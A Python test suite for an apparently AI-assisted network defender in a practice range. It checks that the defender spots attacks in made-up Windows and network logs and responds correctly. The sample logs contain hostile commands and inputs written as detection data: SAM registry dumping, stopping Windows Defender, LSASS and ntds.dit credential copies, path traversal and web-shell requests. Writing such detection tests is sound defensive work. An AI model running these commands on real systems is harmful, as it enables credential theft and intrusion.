"""Runs anywhere: made-up logs, no range, no model. python test_agent.py"""
import ast
import pathlib
import sys
import types
import unittest

HERE = pathlib.Path(__file__).parent
kit, client = types.ModuleType("starter_kit"), types.ModuleType("starter_kit.client")
client.RangeClient, client.RangeError = object, type("RangeError", (RuntimeError,), {})
sys.modules.update({"starter_kit": kit, "starter_kit.client": client})
sys.path.insert(0, str(HERE))
import agent  # noqa: E402

agent.log = lambda *a: None
agent.time.sleep = lambda s: None
HOSTS = [("PC1", "pc-one", "workstation"), ("PC2", "pc-two", "workstation"), ("SRV-FILE", "files", "fileserver"), ("DC01", "dc-one", "dc")]
PAGE = {"autoruns": [{"artifact_id": "a1", "name": "\\Vendor\\Updater"}], "scheduled_tasks": [], "services": []}
PS = "C:\\Windows\\System32\\powershell.exe"


def defender(answer):
    d = agent.Defender(types.SimpleNamespace(host=lambda h: PAGE), "none", watch=True)
    d.learned = True
    for i, name, role in HOSTS:
        d.hosts[i] = {"id": i, "hostname": name, "role": role}
        d.by_name[name] = d.by_name[i.lower()] = i
        d.by_ip["10.0.0.%d" % len(d.hosts)] = i         # PC1 is .1, PC2 .2, the file server .3, the domain controller .4
    d.learn_security([dict(event_id=4624, target_user=u, ip_address="10.0.0.2", logon_type=t) for u, t in (("boss", 3), ("backup", 5), ("ann", 3))]
                     + [dict(event_id=4672, target_user="boss"), dict(event_id=7045, service_name="Upd", image_path="C:\\Windows\\upd.exe", subject_user="boss"),
                        dict(event_id=4769, service_name="OLD/app", ticket_encryption="0x17")])
    d.ask = lambda text: answer
    return d


class Range:
    """Answers actions with the given HTTP errors, one after the other, and then normally."""
    def __init__(self, **errors):
        self.errors, self.calls = errors, []

    def host(self, h):
        return PAGE

    def __getattr__(self, name):
        def call(*args):
            self.calls.append((name,) + args)
            if self.errors.get(name):
                raise client.RangeError("POST /actions -> HTTP %d" % self.errors[name].pop(0))
            return {"ok": True}
        return call


def live(answer, **errors):
    d = defender(answer)
    d.watch, d.c = False, Range(**errors)
    return d


def out(host, image):
    return {"host": host, "event_id": 3, "image": image, "process_id": 7, "source_ip": "10.0.0.9", "destination_ip": "203.0.113.5",
            "destination_port": 443, "user": "u", "timestamp": "2026-01-01T00:00:00Z"}


def startup(host):
    return {"host": host, "event_id": 13, "image": "reg.exe", "user": "u", "details": "C:\\ProgramData\\x.exe",
            "target_object": "HKU\\x\\CurrentVersion\\Run\\\\Vendor\\Updater"}


def remote(host):
    return {"host": host, "event_id": 1, "image": "C:\\ProgramData\\x.exe", "parent_image": "C:\\Windows\\WmiPrvSE.exe",
            "command_line": "x.exe -svc", "process_id": 42, "user": "u"}


class Test(unittest.TestCase):
    def test_python_39_and_size(self):
        src = (HERE / "agent.py").read_text(encoding="utf-8")
        ast.parse(src, feature_version=(3, 9))
        self.assertLess(len(src), 256 * 1024)

    def test_infected_workstation_is_isolated_even_without_haiku(self):
        for answer in ({"options": [1], "why": ""}, None):
            d = defender(answer)
            for r in (out("pc-one", PS), startup("pc-one")):
                d.sysmon(r)
            d.decide()
            self.assertEqual(list(d.done), [("isolate", "PC1")])

    def test_browser_and_local_office_script_are_left_alone(self):
        d = defender(None)
        d.sysmon(out("pc-two", "C:\\Program Files\\Google\\chrome.exe"))
        d.sysmon({"host": "pc-two", "event_id": 1, "image": PS, "parent_image": "C:\\Program Files\\WINWORD.EXE",
                  "command_line": "Get-HotFix", "process_id": 3})
        self.assertEqual(d.options(), [])

    def test_servers_are_cleaned_and_dc_never_isolated(self):
        for host, hid in (("files", "SRV-FILE"), ("dc-one", "DC01")):
            d = defender(None)
            for r in (remote(host), startup(host)):
                d.sysmon(r)
            d.decide()
            self.assertEqual(set(d.done), {("kill_process", hid, 42), ("remove_persistence", hid, "a1")})

    def test_address_staff_use_is_not_blocked(self):
        for staff, blocked in (({"a", "b", "c"}, 0), (set(), 1)):
            d = defender(None)
            d.staff_use["203.0.113.5"] = staff
            for r in (remote("dc-one"), out("dc-one", PS)):
                d.sysmon(r)
            d.decide()
            self.assertEqual(sum(k[0] == "block_ioc" for k in d.done), blocked)

    def test_rescue_spares_dc_and_obeys_haiku(self):
        for answer, saved in ((None, {"PC2", "SRV-FILE"}), ({"options": [], "why": ""}, set())):
            d = defender(answer)
            d.ransom = {"PC1"}
            d.save_what_is_left()
            self.assertEqual({k[1] for k in d.done}, saved)

    def signs(self, sysmon=(), security=()):
        d = defender(None)
        for r in sysmon:
            d.sysmon(r)
        for r in security:
            d.security(r)
        return {h: set(k.signs) for h, k in d.cases.items() if k.signs}

    def test_new_signs_are_seen(self):
        dc = {"host": "dc-one"}
        login = dict(dc, event_id=4624, target_user="boss", ip_address="10.0.0.1", logon_type=3)
        for name, where, sysmon, security in (
                ("weak tickets", "PC1", [], [dict(dc, event_id=4769, target_user="ann", service_name="SQL/x", ip_address="10.0.0.1", ticket_encryption="0x17")]),
                ("password copy", "PC1", [], [login, dict(dc, event_id=4662, subject_user="boss", properties="{1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}")]),
                ("service", "SRV-FILE", [], [dict(host="files", event_id=7045, service_name="abc", image_path="C:\\ProgramData\\a.exe", subject_user="boss")]),
                ("injection", "PC1", [dict(host="pc-one", event_id=8, source_image=PS, target_image="C:\\Windows\\explorer.exe", source_process_id=5)], []),
                ("borrowed login", "PC1", [], [dict(host="pc-one", event_id=4624, target_user="ann", logon_type=9)]),
                ("new login", "PC1", [], [login]),
                ("new login", "PC1", [], [dict(login, logon_type=10)]),
                ("dns tunnel", "PC1", [dict(host="pc-one", event_id=22, image=PS, process_id=5, query_name="%014d.data.example.com" % i) for i in range(15)], [])):
            with self.subTest(name):
                self.assertIn(name, self.signs(sysmon, security).get(where, ()))

    def test_normal_work_gives_no_new_sign(self):
        dc = {"host": "dc-one"}
        self.assertEqual({}, self.signs(
            [dict(host="pc-one", event_id=22, image="chrome.exe", process_id=5, query_name=q) for q in ("www.example.com", "outlook.office365.com") * 20],
            [dict(dc, event_id=4769, target_user="ann", service_name="SQL/x", ip_address="10.0.0.1", ticket_encryption="0x12"),
             dict(dc, event_id=4769, target_user="ann", service_name="OLD/app", ip_address="10.0.0.1", ticket_encryption="0x17"),
             dict(dc, event_id=4662, subject_user="DC-TWO$", properties="1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"),
             dict(host="files", event_id=7045, service_name="Upd", image_path="C:\\Windows\\upd.exe", subject_user="boss"),
             dict(dc, event_id=4624, target_user="boss", ip_address="10.0.0.2", logon_type=3),
             dict(dc, event_id=4624, target_user="ann", ip_address="10.0.0.1", logon_type=3)]))

    def test_one_new_sign_alone_is_never_acted_on_without_haiku(self):
        d = defender(None)
        d.security({"host": "files", "event_id": 7045, "service_name": "abc", "image_path": "C:\\ProgramData\\a.exe", "subject_user": "boss"})
        d.decide()
        self.assertEqual(d.done, {})

    def test_logins_wait_until_normal_is_known(self):
        d = defender(None)
        d.learned = False
        d.security({"host": "dc-one", "event_id": 4624, "target_user": "boss", "ip_address": "10.0.0.1", "logon_type": 3})
        self.assertEqual((len(d.waiting), d.cases.get("PC1")), (1, None))

    def test_a_hiccup_does_not_lose_the_machine(self):
        for errors in ([429], [503, 503], [429] * 4, [429] * 8):
            d = live(None, isolate=list(errors))
            for r in (out("pc-one", PS), startup("pc-one")):
                d.sysmon(r)
            for _ in range(3):
                d.decide()
            self.assertIn(("isolate", "PC1"), d.done, errors)

    def test_plan_b_when_isolation_is_refused(self):
        d = live(None, isolate=[403])
        for r in (out("pc-one", PS), startup("pc-one")):
            d.sysmon(r)
        d.decide()
        d.decide()
        self.assertEqual(set(d.done), {("block_ioc", "203.0.113.5"), ("kill_process", "PC1", 7), ("remove_persistence", "PC1", "a1")})
        self.assertEqual(sum(c[0] == "isolate" for c in d.c.calls), 1)

    def test_plan_b_also_stops_a_known_planted_program(self):
        d = live(None, isolate=[403])
        d.sysmon(startup("pc-one"))
        d.sysmon({"host": "pc-one", "event_id": 1, "image": "C:\\ProgramData\\evil.exe", "process_id": 55, "user": "x",
                  "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "command_line": "evil.exe"})
        d.sysmon(out("pc-one", PS))
        d.decide()
        d.decide()
        self.assertIn(("kill_process", "PC1", 55), d.done)
        self.assertIn(("remove_persistence", "PC1", "a1"), d.done)

    def test_new_admin_is_disabled_without_haiku_but_not_every_new_account(self):
        dc = {"host": "dc-one", "subject_user": "boss"}
        for joins, expected in ((True, {("disable_account", "evil")}), (False, set())):
            d = live(None)
            d.security(dict(dc, event_id=4720, target_user="evil"))
            if joins:
                d.security(dict(dc, event_id=4732, member="evil", group="Administrators"))
            d.decide()
            self.assertEqual(set(d.done), expected)

    def test_haiku_is_asked_once_about_an_account_it_cleared(self):
        d, asked = live(None), []
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.security({"host": "dc-one", "subject_user": "boss", "event_id": 4720, "target_user": "evil"})
        d.decide()
        d.decide()
        self.assertEqual(len(asked), 1)

    def test_dead_model_is_left_alone_for_a_while(self):
        d, calls, real = live(None), [], agent.urllib.request.urlopen
        del d.ask
        agent.urllib.request.urlopen = lambda *a, **k: calls.append(1) or (_ for _ in ()).throw(OSError("down"))
        try:
            self.assertEqual([d.ask("x") for _ in range(5)], [None] * 5)
        finally:
            agent.urllib.request.urlopen = real
        self.assertEqual(len(calls), 2)

    def test_rescue_spares_the_dc_whatever_its_role_is_called(self):
        d = live(None)
        d.hosts["DC01"]["role"], d.ransom = "domain_controller", {"PC1"}
        d.save_what_is_left()
        self.assertNotIn(("isolate", "DC01"), d.c.calls)

    def test_upload_sign(self):
        row = {"id.orig_h": "10.0.0.1", "id.resp_h": "203.0.113.5"}
        for sent, got, ip, seen in ((30000, 148, "203.0.113.5", True), (8848, 5000, "203.0.113.5", False), (512, 0, "203.0.113.5", False),
                                    (30000, 148, "10.0.0.3", False)):
            d = defender(None)
            d.traffic(dict(row, orig_bytes=sent, resp_bytes=got, **{"id.resp_h": ip}))
            self.assertEqual("upload" in getattr(d.cases.get("PC1"), "signs", ()), seen, (sent, got, ip))

    def test_password_copy_is_seen_whatever_the_file_is_called(self):
        for reader, day, seen in ((9, "01", True), (8, "01", False), (9, "02", False)):
            d = defender(None)
            d.sysmon({"host": "pc-one", "event_id": 10, "source_image": "C:\\Windows\\System32\\WerFault.exe", "source_process_id": reader, "timestamp": "2026-01-01T00:00:00Z",
                      "target_image": "C:\\Windows\\System32\\lsass.exe"})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\System32\\WerFault.exe", "process_id": 9, "timestamp": "2026-01-%sT00:00:05Z" % day,
                      "target_filename": "C:\\Users\\Public\\holiday.dmp"})
            self.assertEqual("lsass dump" in getattr(d.cases.get("PC1"), "signs", ()), seen)

    def test_fake_browser_is_not_a_browser(self):
        for path, seen in (("C:\\ProgramData\\Google\\chrome.exe", True), ("C:\\Windows\\Temp\\chrome.exe", True),
                           ("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", False)):
            d = defender(None)
            d.sysmon(out("pc-one", path))
            self.assertEqual("outside" in getattr(d.cases.get("PC1"), "signs", ()), seen, path)

    def test_planted_program_is_found_however_it_was_started(self):
        evil = "C:\\Windows\\Temp\\svc.exe"
        for order in (1, -1):
            d = defender(None)
            for r in (dict(startup("dc-one"), details=evil), {"host": "dc-one", "event_id": 1, "image": evil, "process_id": 55, "user": "x",
                      "parent_image": "C:\\Windows\\System32\\OpenSSH\\sshd.exe", "command_line": "svc.exe"})[::order]:
                d.sysmon(r)
            d.c = Range()
            self.assertIn(("kill_process", ("DC01", 55)), [(a, x) for _, o in d.options() for a, x, _ in o])

    def test_admin_work_alone_is_not_a_case(self):
        d = defender(None)
        k = d.case("pc-one")
        k.add("new login", 2, "x")
        k.add("service", 2, "x")
        k.add("visited", 1, "x")
        self.assertEqual(d.options(), [])
        k.add("outside", 2, "x")
        self.assertEqual(len(d.options()), 1)

    def test_ways_in_without_phishing(self):
        W = "C:\\Windows\\System32\\"
        def start(parent, image, cmd="x", host="pc-one"):
            return {"host": host, "event_id": 1, "image": image, "parent_image": parent, "command_line": cmd, "process_id": 70, "user": "u"}
        def log(event, **k):
            return dict(k, host=k.get("host", "pc-one"), event_id=event)
        cases = {
            "web server opens a shell": ("strange shell", [start(W + "inetsrv\\w3wp.exe", W + "cmd.exe")]),
            "database opens a shell": ("strange shell", [start("C:\\Program Files\\SQL\\sqlservr.exe", W + "cmd.exe")]),
            "shell over SSH": ("strange shell", [start(W + "OpenSSH\\sshd.exe", PS)]),
            "poisoned update": ("unknown program", [start(W + "services.exe", "C:\\ProgramData\\Vendor\\update.exe")]),
            "outside login": ("outside login", [log(4624, target_user="bob", logon_type=10, ip_address="203.0.113.9")]),
            "guessed password": ("password guessing", [log(4625, target_user="user%d" % i, ip_address="203.0.113.9") for i in range(5)]),
            "startup folder": ("startup", [log(11, image=PS, process_id=7, target_filename="C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk")]),
            "hidden WMI trigger": ("startup", [log(20, name="x")]),
            "all passwords from the DC": ("password copy", [log(11, image=PS, process_id=7, target_filename="C:\\Temp\\ntds.dit")]),
            "registry passwords": ("command", [start(W + "cmd.exe", W + "reg.exe", "reg save HKLM\\SAM C:\\sam")]),
            "logs cleared": ("logs cleared", [log(1102, subject_user="bob")]),
            "slow search": ("sweep", [log(3, image=PS, process_id=100 + i, destination_ip="10.0.1.%d" % i, destination_port=445) for i in range(10)]),
        }
        for name, (sign, rows) in cases.items():
            d = defender(None)
            for r in rows:
                (d.security if r["event_id"] > 100 else d.sysmon)(r)
            self.assertIn(sign, getattr(d.cases.get("PC1"), "signs", ()), name)
            self.assertTrue(d.options(), name + ": Haiku is not asked")

    def test_gaps_found_by_the_second_review(self):
        W, T = "C:\\Windows\\System32\\", "2026-01-01T00:00:%02dZ"
        evil = "C:\\ProgramData\\Vendor\\sync.exe"

        def fake_browser(d):
            d.normal_out["c:\\program files\\google\\chrome\\application\\chrome.exe"] = 50
            d.sysmon(out("pc-one", "C:\\ProgramData\\Google\\chrome.exe"))

        def odd_password_file(d):
            d.sysmon({"host": "pc-one", "event_id": 10, "source_image": evil, "source_process_id": 9, "timestamp": T % 1, "target_image": W + "lsass.exe"})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": evil, "process_id": 9, "timestamp": T % 2, "target_filename": "C:\\Users\\Public\\status.bin"})

        def script_dropped_and_run(d):
            f = "C:\\Users\\Public\\audit.vbs"
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\explorer.exe", "process_id": 3, "timestamp": T % 1, "target_filename": f})
            d.sysmon({"host": "pc-one", "event_id": 1, "image": W + "wscript.exe", "parent_image": "C:\\Windows\\explorer.exe", "process_id": 4,
                      "user": "u", "command_line": "wscript.exe " + f})

        def new_admin(d):
            d.security({"host": "pc-one", "event_id": 4732, "member": "ann", "group": "Administrators", "subject_user": "x"})

        for f, sign in ((fake_browser, "outside"), (odd_password_file, "lsass dump"), (script_dropped_and_run, "dropped program"), (new_admin, "new administrator")):
            d = defender(None)
            f(d)
            self.assertIn(sign, getattr(d.cases.get("PC1"), "signs", ()), f.__name__)
            self.assertTrue(d.options(), f.__name__)

    def test_planted_service_can_be_removed(self):
        d = defender(None)
        d.sysmon({"host": "dc-one", "event_id": 13, "image": "C:\\Windows\\System32\\services.exe", "user": "x",
                  "target_object": "HKLM\\SYSTEM\\CurrentControlSet\\Services\\PrintHelper\\ImagePath", "details": '"C:\\ProgramData\\V\\sync.exe" -svc'})
        d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\V\\sync.exe", "parent_image": "C:\\Windows\\System32\\services.exe",
                  "process_id": 49, "user": "x", "command_line": "sync.exe -svc"})
        self.assertIn("printhelper", d.cases["DC01"].entries)
        d.c = Range()
        self.assertIn(("kill_process", ("DC01", 49)), [(a, x) for _, o in d.options() for a, x, _ in o])

    def test_ransom_notes_and_ordinary_files(self):
        def writes(*files):
            d = defender(None)
            for f in files:
                d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\x.exe", "process_id": 3, "timestamp": "2026-01-01T00:00:00Z", "target_filename": f})
            return bool(d.ransom)
        docs = "C:\\Users\\ann\\Documents\\"
        self.assertTrue(writes(*[docs + n + ".qzx" for n in ("a", "b", "c", "d")]))
        self.assertTrue(writes(*[docs + n + ".docx.LOCKED" for n in ("a", "b", "c", "d")]))
        self.assertTrue(writes(docs + "HOW_TO_DECRYPT_FILES.txt"))
        self.assertFalse(writes(docs + "readme.txt"))
        self.assertFalse(writes(*[docs + n + ".docx" for n in ("a", "b", "c", "d")]))

    def test_copied_photos_are_no_encryption(self):
        d = defender(None)
        for n in range(20):
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\Windows\\explorer.exe", "process_id": 3, "timestamp": "2026-01-01T00:00:00Z",
                      "target_filename": "C:\\Users\\ann\\Pictures\\%d.jpg" % n})
            d.sysmon({"host": "pc-one", "event_id": 11, "image": "C:\\x.exe", "process_id": 4 + n, "timestamp": "2026-01-01T00:00:00Z",
                      "target_filename": "C:\\Users\\ann\\Documents\\same.docx.qq"})
        self.assertFalse(d.ransom)

    def test_rescue_is_asked_once_per_wave(self):
        d, asked = defender(None), []
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.ransom.add("PC1")
        d.save_what_is_left()
        d.save_what_is_left()
        self.assertEqual(len(asked), 1)
        d.ransom.add("PC2")
        d.save_what_is_left()
        self.assertEqual(len(asked), 2)

    def test_remote_start_leads_back_to_its_source(self):
        for ids in (("0x5", "0x5"), (None, None)):          # with and without a login number
            d = defender(None)
            ip = [i for i, h in d.by_ip.items() if h == "PC1"][0]
            d.security({"host": "dc-one", "event_id": 4624, "logon_type": 3, "ip_address": ip, "target_user": "svc", "logon_id": ids[0], "timestamp": "2026-01-01T00:00:01Z"})
            d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\s.exe", "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
                      "process_id": 9, "user": "svc", "logon_id": ids[1], "command_line": "s.exe", "timestamp": "2026-01-01T00:00:02Z"})
            self.assertIn("source of attack", d.cases["PC1"].signs)

    def test_unrelated_login_is_not_the_source(self):
        """Found by yossi-agent: a login line without a number, close in time, blamed a clean machine."""
        d = defender(None)
        ip = [i for i, h in d.by_ip.items() if h == "PC1"][0]
        d.sysmon({"host": "dc-one", "event_id": 1, "image": "C:\\ProgramData\\s.exe", "parent_image": "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
                  "process_id": 9, "user": "svc", "logon_id": "0x5", "command_line": "s.exe", "timestamp": "2026-01-01T00:00:02Z"})
        d.security({"host": "dc-one", "event_id": 4624, "logon_type": 3, "ip_address": ip, "target_user": "svc", "logon_id": None, "timestamp": "2026-01-01T00:00:01Z"})
        self.assertNotIn("source of attack", getattr(d.cases.get("PC1"), "signs", ()))

    def test_a_broken_page_or_source_does_not_stop_the_rest(self):
        d = defender(None)
        d.c = Range()
        d.c.host = lambda h: {"autoruns": None, "services": ["x"]}
        d.case("dc-one").entries.add("upd")
        self.assertEqual(d.artifacts("DC01", d.cases["DC01"]), [])

        def broken(*a):
            raise ValueError("x")
        self.assertEqual(d.guard(broken, "sysmon"), [])

    def test_heavier_evidence_is_shown_again(self):
        d, asked = defender(None), []
        d.ask = lambda text: asked.append(text) or {"options": [], "why": ""}
        d.case("pc-one").add("outside", 2, "x")
        d.decide()
        d.decide()
        self.assertEqual(len(asked), 1)
        d.case("pc-one").add("outside", 3, "x")
        d.decide()
        self.assertEqual(len(asked), 2)

    def test_web_server_log(self):
        for path, seen in (("/login", False), ("/api/orders?id=1", False), ("/app/../../windows/win.ini", True), ("/uploads/x.aspx?cmd=whoami", True)):
            d = defender(None)
            d.web({"host": "pc-one", "path": path, "user_agent": "Mozilla/5.0", "remote_ip": "203.0.113.5", "method": "GET", "status": "200"})
            self.assertEqual("web attack" in getattr(d.cases.get("PC1"), "signs", ()), seen, path)

    def test_ordinary_lines_like_those_are_no_case(self):
        W, d = "C:\\Windows\\System32\\", defender(None)
        for parent, image in ((W + "services.exe", W + "msiexec.exe"), ("C:\\Windows\\explorer.exe", W + "mshta.exe"),
                              (W + "services.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe")):
            d.sysmon({"host": "pc-one", "event_id": 1, "image": image, "parent_image": parent, "command_line": "x", "process_id": 1, "user": "u"})
        for i in range(9):
            d.security({"host": "pc-one", "event_id": 4625, "target_user": "user%d" % i, "ip_address": "-"})
        d.security({"host": "pc-one", "event_id": 4624, "target_user": "bob", "logon_type": 2, "ip_address": "-"})
        self.assertEqual(d.options(), [])

    def test_several_weak_signs_are_worth_a_question(self):
        d = defender(None)
        for i, name in enumerate(("office script", "lsass", "dropped program")):
            self.assertEqual(d.options(), [])
            d.case("pc-one").add(name, 1, "x")
        self.assertEqual(len(d.options()), 1)

    def test_parts_from_elad(self):
        """Each line of an attack gives its sign; the ordinary line next to it gives none."""
        W, V = "C:\\Windows\\System32\\", "C:\\ProgramData\\Vendor\\"
        run = lambda image, cmd="x": ("sysmon", dict(event_id=1, image=image, parent_image=W + "svchost.exe", command_line=cmd, process_id=7))
        reads = lambda image: ("sysmon", dict(event_id=10, source_image=image, target_image=W + "lsass.exe", source_process_id=7, granted_access="0x1010"))
        task = lambda cmd: ("security", dict(event_id=4698, subject_user="LocalSystem", task_name="Upd", command=cmd))
        scan = lambda ev, **k: ("scanner", dict(k, event_id=ev))
        for sign, bad, good in (
                ("false name", run(V + "svchost.exe"), run(W + "svchost.exe")),
                ("protection off", run(PS, "powershell Add-MpPreference -ExclusionPath C:\\ProgramData"), run(PS, "powershell Get-MpPreference")),
                ("protection off", run(W + "sc.exe", "sc stop WinDefend"), run(W + "sc.exe", "sc query WinDefend")),
                ("lsass", reads(V + "MsMpEng.exe"), reads("C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe")),
                ("lsass", reads(V + "WerFault.exe"), reads(W + "WerFault.exe")),
                ("task", task(V + "s.exe"), task("C:\\Program Files\\Zoom\\bin\\ZoomUpdate.exe /c")),
                ("protection off", scan(1150, rtp="disabled"), scan(1150, rtp="enabled", tamper_protection="enabled", product_status="running")),
                ("scanner alarm", scan(1116, threat_name="x"), scan(1001, threats_found=0))):
            for (read, line), seen in ((bad, True), (good, False)):
                d = defender(None)
                getattr(d, read)(dict(line, host="pc-one", timestamp="2026-12-23T12:00:00Z", user="u"))
                self.assertEqual(sign in getattr(d.cases.get("PC1"), "signs", ()), seen, (sign, line))

    def test_theft_in_small_or_padded_pieces(self):
        for sent, got, staff, seen in ((900, 100, 0, True), (900, 800, 0, False), (900, 100, 3, False)):
            d = defender(None)
            d.staff_use["203.0.113.5"] = set(range(staff))
            for _ in range(20):
                d.traffic({"id.orig_h": "10.0.0.1", "id.resp_h": "203.0.113.5", "orig_bytes": sent, "resp_bytes": got})
            self.assertEqual("upload" in getattr(d.cases.get("PC1"), "signs", ()), seen, (sent, got, staff))

    def test_kept_connections(self):
        """Answers, errors, packed answers, a connection the other side closed, and an answer that never comes."""
        import gzip, http.server, threading, urllib.error, urllib.request
        opened, wait = [], threading.Event()

        class H(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def setup(self):
                opened.append(self)
                super().setup()

            def do_GET(self):
                if self.path == "/hang":
                    wait.wait(5)
                body = gzip.compress(b"hello") if self.headers.get("Accept-Encoding") == "gzip" else b"hello"
                self.send_response(404 if self.path == "/no" else 200)
                self.send_header("Content-Length", str(len(body)))
                if body != b"hello":
                    self.send_header("Content-Encoding", "gzip")
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass
        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        server.daemon_threads = True
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        self.addCleanup(wait.set)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        address = "127.0.0.1:%d" % server.server_port
        get = lambda path, **k: agent.quick_open(urllib.request.Request("http://" + address + path), **k).read()
        self.assertEqual([get("/"), get("/"), get("/")], [b"hello"] * 3)
        self.assertEqual(len(opened), 1)                                # one connection for all three
        with self.assertRaises(urllib.error.HTTPError) as e:
            get("/no")
        self.assertEqual((e.exception.code, e.exception.read()), (404, b"hello"))
        agent.IDLE[address][-1][1].sock.close()
        self.assertEqual(get("/"), b"hello")
        with self.assertRaises(OSError):
            get("/hang", timeout=0.2)

    def test_only_rare_signs_are_marked_for_haiku(self):
        d, seen = defender(None), []
        d.ask = lambda text: seen.append(text) or {"options": [], "why": ""}
        d.sysmon({"host": "pc-one", "event_id": 1, "image": PS, "parent_image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "command_line": "whoami", "process_id": 5,
                  "timestamp": "2026-12-23T12:00:00Z"})
        d.decide()
        self.assertIn("- strange shell (RARE):", seen[0])
        d = defender(None)
        d.ask = lambda text: seen.append(text) or {"options": [], "why": ""}
        for r in (out("pc-one", PS), startup("pc-one")):
            d.sysmon(r)
        d.decide()
        self.assertNotIn("(RARE)", seen[-1])

    def test_admin_work_is_not_an_attack_unless_it_comes_from_a_held_machine(self):
        wmi = "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"
        at = {"timestamp": "2026-12-23T12:00:00Z"}
        tool = dict(at, host="pc-two", event_id=1, image=PS, parent_image=wmi, command_line="inventory.ps1", process_id=5, user="boss", logon_id="0x9")
        login = lambda ip: dict(at, host="pc-two", event_id=4624, target_user="boss", logon_type=3, ip_address=ip, logon_id="0x9")
        weight = lambda d, pc, sign: d.cases[pc].signs.get(sign, (0,))[0] if pc in d.cases else 0
        for ip, held, tool_weight, source_weight in (("10.0.0.3", False, 2, 1), ("10.0.0.3", True, 2, 1), ("10.0.0.1", True, 3, 1), (None, True, 3, 0)):
            d = defender({"options": [], "why": ""})
            if ip:
                d.security(login(ip))
            d.sysmon(tool)
            if held:
                for r in (out("pc-one", "C:\\ProgramData\\s.exe"),) * 3 + (startup("pc-one"),):
                    d.sysmon(r)
            d.decide()
            self.assertEqual(weight(d, "PC2", "remote start"), tool_weight, (ip, held))
            self.assertEqual(weight(d, d.by_ip.get(ip), "source of attack"), source_weight, (ip, held))
        d = defender({"options": [], "why": ""})                    # the target shows more: the way back counts
        for r in (tool, out("pc-two", "C:\\ProgramData\\s.exe")):
            d.sysmon(r)
        d.security(login("10.0.0.3"))
        d.decide()
        self.assertEqual(weight(d, "SRV-FILE", "source of attack"), 4)

    def test_only_the_file_server_and_the_domain_controller_stay_connected(self):
        for pc, name, action in (("SRV-WEB", "web-one", "isolate"), ("SRV-FILE", "files", "kill_process"), ("DC01", "dc-one", "kill_process")):
            d = live({"options": [1, 2, 3], "why": ""})
            d.hosts["SRV-WEB"] = {"id": "SRV-WEB", "hostname": "web-one", "role": "fileserver"}
            d.by_name["web-one"] = "SRV-WEB"
            d.sysmon({"host": name, "event_id": 1, "image": PS, "parent_image": "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "command_line": "whoami", "process_id": 5,
                      "timestamp": "2026-12-23T12:00:00Z"})
            d.decide()
            self.assertEqual([c[:2] for c in d.c.calls if c[0] != "scorecard"][:1], [(action, pc)])
            self.assertEqual(any(c[0] == "isolate" for c in d.c.calls), action == "isolate")

    def test_an_entry_that_only_one_machine_has_was_planted(self):
        d = live({"options": [1], "why": ""})
        for i in range(6):
            d.hosts["W%d" % i] = {"id": "W%d" % i, "hostname": "w%d" % i, "role": "workstation"}
        script = {"artifact_id": "a9", "type": "iis_handler", "name": "x.asp", "path": "C:\\inetpub\\wwwroot\\x.asp"}
        d.c.host = lambda h: dict(PAGE, autoruns=PAGE["autoruns"] + [script]) if h == "SRV-FILE" else PAGE

        def once(s):
            d.over = True
        real, agent.time.sleep = agent.time.sleep, once
        try:
            d.sweep()
        finally:
            agent.time.sleep = real
        d.over = False
        self.assertEqual({h: [a["name"] for a in v] for h, v in d.planted.items()}, {"SRV-FILE": ["x.asp"]})
        d.decide()
        self.assertIn(("remove_persistence", "SRV-FILE", "a9"), d.done)

    def test_what_staff_do_every_day_is_not_even_a_question(self):
        d, seen = defender(None), []
        d.ask = lambda text: seen.append(text) or {"options": [], "why": ""}
        for cmd in ("net localgroup administrators", "nltest /dclist:", "whoami /priv"):
            d.sysmon({"host": "pc-one", "event_id": 1, "image": "C:\\Windows\\System32\\%s.exe" % cmd.split()[0], "parent_image": "C:\\Windows\\explorer.exe",
                      "command_line": cmd, "process_id": 5, "timestamp": "2026-12-23T12:00:00Z"})
        d.decide()
        self.assertEqual(seen, [])

    def test_nothing_is_done_after_the_end(self):
        d = live({"options": [1], "why": ""})
        d.done[("isolate", "PC2")] = 0
        d.c.scorecard = lambda: {"outcome": "evicted"}
        for r in (out("pc-one", "C:\\ProgramData\\s.exe"),) * 3 + (startup("pc-one"),):
            d.sysmon(r)
        d.decide()
        self.assertEqual((d.over, d.c.calls), (True, []))

    def test_a_second_program_after_the_cleanup_is_his_too(self):
        d = live({"options": [], "why": ""})
        begin = lambda pid, path, parent: d.sysmon({"host": "files", "event_id": 1, "image": path, "parent_image": parent, "command_line": "x", "process_id": pid,
                                                    "timestamp": "2026-12-23T12:00:00Z"})
        begin(11, "C:\\ProgramData\\one.exe", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")
        begin(12, "C:\\ProgramData\\old.exe", "C:\\Windows\\explorer.exe")
        k = d.cases["SRV-FILE"]
        k.pids[12] = "old.exe"
        k.seen[11] = k.seen[12] = agent.time.time() - 20
        d.done[("kill_process", "SRV-FILE", 11)] = agent.time.time() - 10
        self.assertEqual(d.options(), [])                       # nothing new: no reason to disconnect the file server
